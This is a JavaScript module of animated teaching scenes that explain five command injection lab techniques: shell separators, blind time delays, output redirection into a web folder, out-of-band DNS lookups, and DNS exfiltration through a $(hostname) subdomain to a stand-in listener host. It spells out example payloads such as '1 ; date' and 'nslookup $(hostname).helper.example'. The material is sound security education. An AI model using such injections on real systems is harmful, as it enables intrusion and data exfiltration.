/**
 * Step-by-step ScenePlayer motion graphics for the 5 Command Injection cockpit labs.
 * Every scene uses harmless parallel examples so learners understand the mechanism
 * clearly without spoiling the exact payload that solves the lab.
 */
import { lerp } from './scene-player.js?v=20261201b';

const MONO = 'JetBrains Mono, monospace';

// =====================================================================
// Lab 1: Visible command chaining into /bin/sh -c
// =====================================================================

export const ciLab1VisibleChainScene = {
    label: 'Animation: when server code glues user text into one shell string, a separator like ; makes /bin/sh run a second command and print its output on the page.',
    width: 880,
    height: 400,
    steps: [
        { title: 'Normal check: one store number', text: 'Code glues productId=1 and storeId=1 into stockreport.sh 1 1 and hands that string to /bin/sh.', seconds: 5, follow: [[0, 220]] },
        { title: 'Adding a shell separator', text: 'Suppose storeId holds 1 ; date instead of just 1.', seconds: 5, follow: [[0, 240]] },
        { title: '/bin/sh splits at the separator', text: 'The shell finishes stockreport.sh 1 and then treats date as a brand-new command.', seconds: 5.5, follow: [[0, 650]] },
        { title: 'Both outputs come back in the page', text: 'Because the server captures stdout and returns it, you see the extra command answer right away.', seconds: 5, follow: [[0, 650]] }
    ],
    art: `
        <rect width="880" height="400" fill="#0b1226"/>
        <rect x="26" y="34" width="404" height="332" rx="14" fill="#111c33" stroke="#475569" stroke-width="2"/>
        <text x="228" y="66" text-anchor="middle" font-size="16" font-weight="700" fill="#e2e8f0">Web App String Builder</text>

        <text x="48" y="106" font-size="13.5" fill="#94a3b8">storeId input</text>
        <rect x="48" y="114" width="360" height="38" rx="8" fill="#0f172a" stroke="#334155"/>
        <text data-k="inp" x="64" y="138" font-size="15" font-weight="700" font-family="${MONO}" fill="#67e8f9"></text>

        <text x="48" y="182" font-size="13.5" fill="#94a3b8">Full string sent to /bin/sh -c</text>
        <rect data-k="strBox" x="48" y="190" width="360" height="72" rx="8" fill="#0f172a" stroke="#334155" stroke-width="2"/>
        <text x="64" y="218" font-size="14.5" font-weight="700" font-family="${MONO}" fill="#fde68a">stockreport.sh 1</text>
        <text data-k="joinedTail" x="64" y="244" font-size="14.5" font-weight="700" font-family="${MONO}" fill="#67e8f9"></text>

        <text data-k="splitHint" x="228" y="302" text-anchor="middle" font-size="13" font-weight="700" fill="#fb7185" opacity="0">The shell sees ";" and splits into 2 commands</text>

        <rect x="454" y="34" width="400" height="332" rx="14" fill="#020617" stroke="#10b981" stroke-width="2"/>
        <text x="654" y="66" text-anchor="middle" font-size="16" font-weight="700" fill="#e2e8f0">/bin/sh Execution &amp; HTTP Reply</text>

        <rect data-k="cmd1Box" x="480" y="92" width="348" height="44" rx="8" fill="#0f172a" stroke="#334155" stroke-width="2"/>
        <text x="498" y="119" font-size="14" font-weight="700" font-family="${MONO}" fill="#a7f3d0">1. stockreport.sh 1  →  "342 units"</text>

        <rect data-k="cmd2Box" x="480" y="152" width="348" height="44" rx="8" fill="#0f172a" stroke="#334155" stroke-width="2" opacity="0"/>
        <text data-k="cmd2Txt" x="498" y="179" font-size="14" font-weight="700" font-family="${MONO}" fill="#fde68a" opacity="0">2. date  →  "Wed Dec 02 09:00"</text>

        <text x="480" y="228" font-size="13.5" fill="#94a3b8">HTTP Response Body</text>
        <rect x="480" y="236" width="348" height="106" rx="10" fill="#0f172a" stroke="#334155"/>
        <text data-k="resp1" x="498" y="270" font-size="14.5" font-weight="700" font-family="${MONO}" fill="#e2e8f0" opacity="0">342 units</text>
        <text data-k="resp2" x="498" y="300" font-size="14.5" font-weight="700" font-family="${MONO}" fill="#34d399" opacity="0">Wed Dec 02 09:00</text>`,
    update(c) {
        const split = c.linear(1, 0, 0.1) >= 1;
        c.text('inp', split ? '1 ; date'.slice(0, Math.round(8 * c.linear(1, 0.4, 2.2))) : '1');
        c.text('joinedTail', split ? '1 ; date'.slice(0, Math.round(8 * c.linear(1, 1.0, 2.8))) : '1');
        c.attr('strBox', 'stroke', split && c.p(2, 0.1, 0.5) > 0.5 ? '#fb7185' : '#334155');
        c.show('splitHint', c.p(2, 0.2, 0.8));
        c.attr('cmd1Box', 'stroke', c.p(0, 1.5, 2.2) > 0.5 ? '#10b981' : '#334155');
        c.show('cmd2Box', c.p(2, 0.8, 1.4));
        c.show('cmd2Txt', c.p(2, 0.8, 1.4));
        c.attr('cmd2Box', 'stroke', c.p(2, 1.4, 2.0) > 0.5 ? '#fbbf24' : '#334155');
        c.show('resp1', split ? c.p(3, 0.2, 0.7) : c.p(0, 2.2, 3));
        c.show('resp2', c.p(3, 0.8, 1.5));
    }
};

// =====================================================================
// Lab 2: Blind time delay when stdout goes to /dev/null
// =====================================================================

export const ciLab2TimeDelayScene = {
    label: 'Animation: stdout disappears into /dev/null, so you cannot see printed output, yet waiting for a slow second command visibly delays the HTTP response clock.',
    width: 880,
    height: 400,
    steps: [
        { title: 'Output goes to /dev/null', text: 'The server sends all output to /dev/null and always replies with the same "Thank you" message.', seconds: 5, follow: [[0, 240]] },
        { title: 'Fake email fails first command', text: 'If you pass a separator like || after bad text (test@x), mail fails (exit 1), so || triggers command 2.', seconds: 5.5, follow: [[0, 440]] },
        { title: 'A timed pause holds the server', text: 'Command 2 runs something harmless that waits (like sleep 3). The server waits before replying.', seconds: 6, follow: [[0, 680]] },
        { title: 'Timing confirms execution', text: 'Even with zero printed words, jumping from 15 ms to 3,000 ms proves your command ran.', seconds: 5, follow: [[0, 680]] }
    ],
    art: `
        <rect width="880" height="400" fill="#0b1226"/>
        <rect x="26" y="34" width="400" height="332" rx="14" fill="#111c33" stroke="#475569" stroke-width="2"/>
        <text x="226" y="66" text-anchor="middle" font-size="16" font-weight="700" fill="#e2e8f0">Hidden Output &amp; Failure Chain</text>

        <text x="48" y="106" font-size="13.5" fill="#94a3b8">Shell command built by server</text>
        <rect x="48" y="114" width="356" height="62" rx="8" fill="#0f172a" stroke="#334155"/>
        <text x="62" y="140" font-size="13.5" font-weight="700" font-family="${MONO}" fill="#fde68a">mail ... <tspan fill="#67e8f9">test@x || sleep 3 ||</tspan></text>
        <text x="62" y="164" font-size="13" font-family="${MONO}" fill="#94a3b8">... &gt; /dev/null 2&gt;&amp;1</text>

        <rect data-k="failBox" x="48" y="198" width="166" height="68" rx="10" fill="#0f172a" stroke="#334155" stroke-width="2"/>
        <text x="131" y="226" text-anchor="middle" font-size="13.5" font-weight="700" font-family="${MONO}" fill="#e2e8f0">1. mail</text>
        <text data-k="failLbl" x="131" y="250" text-anchor="middle" font-size="12.5" font-weight="700" fill="#fb7185" opacity="0">Exit 1 (failed)</text>

        <rect data-k="sleepBox" x="238" y="198" width="166" height="68" rx="10" fill="#0f172a" stroke="#334155" stroke-width="2" opacity="0"/>
        <text x="321" y="226" text-anchor="middle" font-size="13.5" font-weight="700" font-family="${MONO}" fill="#fde68a">2. sleep 3</text>
        <text data-k="sleepLbl" x="321" y="250" text-anchor="middle" font-size="12.5" font-weight="700" fill="#fbbf24">Running...</text>

        <rect x="48" y="286" width="356" height="58" rx="10" fill="#020617" stroke="#334155"/>
        <text x="226" y="313" text-anchor="middle" font-size="13.5" font-weight="700" fill="#94a3b8">stdout/stderr  →  /dev/null (discarded)</text>
        <text x="226" y="333" text-anchor="middle" font-size="12" fill="#64748b">Browser receives fixed text: "Thank you!"</text>

        <rect x="454" y="34" width="400" height="332" rx="14" fill="#020617" stroke="#f59e0b" stroke-width="2"/>
        <text x="654" y="66" text-anchor="middle" font-size="16" font-weight="700" fill="#e2e8f0">Browser Response Clock</text>
        <circle cx="654" cy="186" r="82" fill="#0f172a" stroke="#334155" stroke-width="4"/>
        <line data-k="hand" x1="654" y1="186" x2="654" y2="118" stroke="#fbbf24" stroke-width="4" stroke-linecap="round"/>
        <circle cx="654" cy="186" r="6" fill="#fbbf24"/>
        <text data-k="clockTxt" x="654" y="302" text-anchor="middle" font-size="20" font-weight="700" font-family="${MONO}" fill="#fbbf24">0.0 s</text>
        <text data-k="doneBadge" x="654" y="338" text-anchor="middle" font-size="13.5" font-weight="700" fill="#34d399" opacity="0">HTTP 200 OK arrived late!</text>`,
    update(c) {
        c.attr('failBox', 'stroke', c.p(1, 0.2, 0.8) > 0.5 ? '#fb7185' : '#334155');
        c.show('failLbl', c.p(1, 0.5, 1.2));
        c.show('sleepBox', c.p(1, 1.8, 2.6));
        const running = c.p(2, 0.2, 5.2);
        c.attr('sleepBox', 'stroke', running > 0 && running < 1 ? '#fbbf24' : '#334155');
        const angle = -Math.PI / 2 + running * Math.PI * 1.5;
        c.attr('hand', 'x2', (654 + Math.cos(angle) * 66).toFixed(1));
        c.attr('hand', 'y2', (186 + Math.sin(angle) * 66).toFixed(1));
        c.text('clockTxt', `${(running * 3.0).toFixed(1)} s`);
        c.show('doneBadge', c.p(3, 0.1, 0.7));
    }
};

// =====================================================================
// Lab 3: Redirecting stdout into a web-served folder
// =====================================================================

export const ciLab3RedirectScene = {
    label: 'Animation: when time delays are blocked, redirecting stdout with > saves a command answer into a public folder where the browser can open it.',
    width: 880,
    height: 400,
    steps: [
        { title: 'Timing is blocked, stdout is muted', text: 'The server rejects ping/sleep, and the mail command prints nowhere on the page.', seconds: 5, follow: [[0, 220]] },
        { title: 'The > symbol saves output to disk', text: 'Appending > /var/www/images/note.txt asks the shell to write the command output into a file.', seconds: 5.5, follow: [[0, 440]] },
        { title: 'Output lands inside the images folder', text: 'The shell creates note.txt inside /var/www/images/, which visitors can already fetch.', seconds: 5, follow: [[0, 680]] },
        { title: 'Fetch the saved file to read it', text: 'Opening /image?filename=note.txt reads the text your hidden command saved.', seconds: 5, follow: [[0, 680]] }
    ],
    art: `
        <rect width="880" height="400" fill="#0b1226"/>
        <rect x="26" y="34" width="420" height="332" rx="14" fill="#111c33" stroke="#475569" stroke-width="2"/>
        <text x="236" y="66" text-anchor="middle" font-size="16" font-weight="700" fill="#e2e8f0">Redirecting With &gt;</text>

        <text x="48" y="106" font-size="13.5" fill="#94a3b8">Example input</text>
        <rect x="48" y="114" width="376" height="58" rx="8" fill="#0f172a" stroke="#334155"/>
        <text x="62" y="138" font-size="13.5" font-weight="700" font-family="${MONO}" fill="#67e8f9">x || date &gt; /var/www/images/note.txt ||</text>
        <text x="62" y="159" font-size="12" fill="#94a3b8">"&gt;" captures stdout of date before it vanishes</text>

        <rect x="48" y="200" width="150" height="58" rx="10" fill="#0f172a" stroke="#38bdf8" stroke-width="2"/>
        <text x="123" y="226" text-anchor="middle" font-size="14" font-weight="700" font-family="${MONO}" fill="#e2e8f0">date</text>
        <text x="123" y="246" text-anchor="middle" font-size="11.5" fill="#94a3b8">produces text</text>

        <path d="M 204 229 H 398" fill="none" stroke="#10b981" stroke-width="4" stroke-dasharray="7 5"/>
        <g data-k="pkt" opacity="0">
            <rect x="-56" y="-16" width="112" height="32" rx="8" fill="#10b981"/>
            <text y="5" text-anchor="middle" font-size="12.5" font-weight="700" font-family="${MONO}" fill="#ffffff">Wed Dec 02</text>
        </g>

        <text x="48" y="308" font-size="13" fill="#94a3b8">Notice: this works only in folders the web user can write to.</text>

        <rect x="468" y="34" width="386" height="332" rx="14" fill="#020617" stroke="#10b981" stroke-width="2"/>
        <text x="661" y="66" text-anchor="middle" font-size="16" font-weight="700" fill="#e2e8f0">/var/www/images/</text>
        <rect x="494" y="96" width="334" height="82" rx="10" fill="#0f172a" stroke="#334155"/>
        <text x="514" y="128" font-size="13.5" font-family="${MONO}" fill="#94a3b8">existing: 12.jpg, banner.png</text>
        <text data-k="newFile" x="514" y="158" font-size="14" font-weight="700" font-family="${MONO}" fill="#34d399" opacity="0">created:  note.txt</text>

        <text x="494" y="216" font-size="13.5" fill="#94a3b8">GET /image?filename=note.txt</text>
        <rect x="494" y="226" width="334" height="106" rx="10" fill="#0f172a" stroke="#334155"/>
        <text data-k="httpOut" x="514" y="274" font-size="15" font-weight="700" font-family="${MONO}" fill="#fde68a" opacity="0">Wed Dec 02 09:05 UTC</text>`,
    update(c) {
        const move = c.p(1, 0.8, 3.0);
        c.show('pkt', move > 0 && c.p(2, 0.2, 0.8) < 1);
        c.place('pkt', lerp(230, 505, move), 229);
        c.show('newFile', c.p(2, 0.3, 1.0));
        c.show('httpOut', c.p(3, 0.5, 1.3));
    }
};

// =====================================================================
// Lab 4: Async worker + Out-of-band DNS ping
// =====================================================================

export const ciLab4OutOfBandDnsScene = {
    label: 'Animation: when the web server replies immediately and /var/www/images is read-only, a background command can still trigger a DNS lookup to an external listener.',
    width: 880,
    height: 400,
    steps: [
        { title: 'Web server replies in 4 ms', text: 'The app drops your feedback into a background queue and answers HTTP 200 right away, so sleep fails.', seconds: 5, follow: [[0, 180]] },
        { title: 'Disk is read-only too', text: 'Trying > into /var/www/images fails with EROFS, so no files can be written either.', seconds: 4.5, follow: [[0, 440]] },
        { title: 'Worker asks DNS about your domain', text: 'In the background, a lookup tool (like nslookup test.helper.example) leaves the server.', seconds: 6, follow: [[0, 460], [1, 740]] },
        { title: 'External DNS listener sees it arrive', text: 'Your external listener logs the incoming lookup, proving the shell ran.', seconds: 5, follow: [[0, 720]] }
    ],
    art: `
        <rect width="880" height="400" fill="#0b1226"/>
        <rect x="24" y="42" width="240" height="316" rx="14" fill="#111c33" stroke="#38bdf8" stroke-width="2"/>
        <text x="144" y="76" text-anchor="middle" font-size="15.5" font-weight="700" fill="#e2e8f0">1. Web Server</text>
        <rect x="44" y="106" width="200" height="72" rx="10" fill="#0f172a" stroke="#334155"/>
        <text x="144" y="136" text-anchor="middle" font-size="13.5" font-weight="700" fill="#34d399">HTTP 200 OK (4 ms)</text>
        <text x="144" y="158" text-anchor="middle" font-size="12" fill="#94a3b8">Does not wait!</text>
        <rect x="44" y="206" width="200" height="90" rx="10" fill="#0f172a" stroke="#334155"/>
        <text x="144" y="242" text-anchor="middle" font-size="13" font-weight="700" fill="#fb7185">Web folder: Read-Only</text>
        <text x="144" y="266" text-anchor="middle" font-size="12" fill="#94a3b8">&gt; file fails (EROFS)</text>

        <rect x="304" y="42" width="272" height="316" rx="14" fill="#111c33" stroke="#f59e0b" stroke-width="2"/>
        <text x="440" y="76" text-anchor="middle" font-size="15.5" font-weight="700" fill="#e2e8f0">2. Background Worker</text>
        <rect x="324" y="110" width="232" height="96" rx="10" fill="#0f172a" stroke="#334155"/>
        <text x="340" y="142" font-size="13" font-family="${MONO}" fill="#94a3b8">/bin/sh -c ...</text>
        <text data-k="workerCmd" x="340" y="172" font-size="13" font-weight="700" font-family="${MONO}" fill="#fde68a" opacity="0">nslookup test.helper.example</text>

        <path d="M 556 266 H 646" fill="none" stroke="#22d3ee" stroke-width="4" stroke-dasharray="6 5"/>
        <g data-k="dnsPkt" opacity="0">
            <rect x="-54" y="-15" width="108" height="30" rx="8" fill="#0284c7"/>
            <text y="5" text-anchor="middle" font-size="12" font-weight="700" font-family="${MONO}" fill="#ffffff">DNS Lookup</text>
        </g>

        <rect x="616" y="42" width="240" height="316" rx="14" fill="#020617" stroke="#10b981" stroke-width="2"/>
        <text x="736" y="76" text-anchor="middle" font-size="15.5" font-weight="700" fill="#e2e8f0">3. DNS Listener</text>
        <rect x="636" y="110" width="200" height="206" rx="10" fill="#0f172a" stroke="#334155"/>
        <text x="652" y="140" font-size="12.5" fill="#94a3b8">Incoming Query Log:</text>
        <text data-k="dnsLog1" x="652" y="176" font-size="12.5" font-weight="700" font-family="${MONO}" fill="#34d399" opacity="0">A? test.helper</text>
        <text data-k="dnsLog2" x="652" y="198" font-size="12.5" font-weight="700" font-family="${MONO}" fill="#34d399" opacity="0">   .example</text>`,
    update(c) {
        c.show('workerCmd', c.p(2, 0.2, 0.9));
        const fly = c.p(2, 1.5, 4.2);
        c.show('dnsPkt', fly > 0 && c.p(3, 0.3, 0.8) < 1);
        c.place('dnsPkt', lerp(490, 700, fly), 266);
        c.show('dnsLog1', c.p(3, 0.2, 0.8));
        c.show('dnsLog2', c.p(3, 0.2, 0.8));
    }
};

// =====================================================================
// Lab 5: Exfiltrating command output inside a DNS subdomain
// =====================================================================

export const ciLab5DnsExfilScene = {
    label: 'Animation: putting a command inside $(...) makes the shell paste its answer straight into a DNS subdomain name sent to your external listener.',
    width: 880,
    height: 400,
    steps: [
        { title: 'Put a command inside the domain', text: 'In nslookup $(hostname).helper.example, the $(...) sits inside the subdomain spot.', seconds: 5, follow: [[0, 230]] },
        { title: 'Step 1: the inner command runs first', text: 'The shell pauses nslookup, runs hostname, and receives a single word like mail01.', seconds: 5.5, follow: [[0, 320]] },
        { title: 'Step 2: the outer lookup sends that word', text: 'The shell glues the answer in, turning it into nslookup mail01.helper.example.', seconds: 5.5, follow: [[0, 560]] },
        { title: 'The DNS listener records your answer', text: 'You read "mail01" right out of the subdomain name that landed in the DNS log.', seconds: 5, follow: [[0, 720]] }
    ],
    art: `
        <rect width="880" height="400" fill="#0b1226"/>
        <rect x="26" y="34" width="446" height="332" rx="14" fill="#111c33" stroke="#475569" stroke-width="2"/>
        <text x="249" y="66" text-anchor="middle" font-size="16" font-weight="700" fill="#e2e8f0">Subshell Inside a Domain Name</text>

        <text x="48" y="106" font-size="13.5" fill="#94a3b8">Original line</text>
        <rect x="48" y="114" width="402" height="46" rx="8" fill="#0f172a" stroke="#334155"/>
        <text x="64" y="142" font-size="14.5" font-weight="700" font-family="${MONO}" fill="#e2e8f0">nslookup <tspan fill="#f472b6">$(hostname)</tspan>.helper.example</text>

        <rect data-k="subBox" x="48" y="182" width="402" height="66" rx="10" fill="#0f172a" stroke="#334155" stroke-width="2" opacity="0"/>
        <text x="64" y="210" font-size="13" fill="#94a3b8">Step 1: run inner $(hostname)</text>
        <text x="64" y="234" font-size="15" font-weight="700" font-family="${MONO}" fill="#34d399">result = "mail01"</text>

        <rect data-k="outerBox" x="48" y="268" width="402" height="66" rx="10" fill="#0f172a" stroke="#334155" stroke-width="2" opacity="0"/>
        <text x="64" y="296" font-size="13" fill="#94a3b8">Step 2: outer command runs with answer</text>
        <text x="64" y="320" font-size="14.5" font-weight="700" font-family="${MONO}" fill="#fde68a">nslookup <tspan fill="#34d399">mail01</tspan>.helper.example</text>

        <rect x="504" y="34" width="350" height="332" rx="14" fill="#020617" stroke="#10b981" stroke-width="2"/>
        <text x="679" y="66" text-anchor="middle" font-size="16" font-weight="700" fill="#e2e8f0">External DNS Listener</text>
        <rect x="528" y="108" width="302" height="222" rx="10" fill="#0f172a" stroke="#334155"/>
        <text x="546" y="142" font-size="13" fill="#94a3b8">Captured query:</text>
        <text data-k="logDomain" x="546" y="186" font-size="15" font-weight="700" font-family="${MONO}" fill="#34d399" opacity="0">mail01.helper.example</text>
        <rect data-k="hl" x="542" y="164" width="64" height="32" rx="6" fill="none" stroke="#fbbf24" stroke-width="2.5" opacity="0"/>
        <text data-k="note" x="546" y="244" font-size="13.5" font-weight="700" fill="#fde68a" opacity="0">Answer appears in the subdomain!</text>`,
    update(c) {
        c.show('subBox', c.p(1, 0.3, 1.0));
        c.attr('subBox', 'stroke', c.p(1, 0.6, 1.4) > 0.5 ? '#f472b6' : '#334155');
        c.show('outerBox', c.p(2, 0.3, 1.0));
        c.attr('outerBox', 'stroke', c.p(2, 0.6, 1.4) > 0.5 ? '#fbbf24' : '#334155');
        c.show('logDomain', c.p(3, 0.2, 0.8));
        c.show('hl', c.p(3, 0.9, 1.5));
        c.show('note', c.p(3, 1.2, 1.8));
    }
};
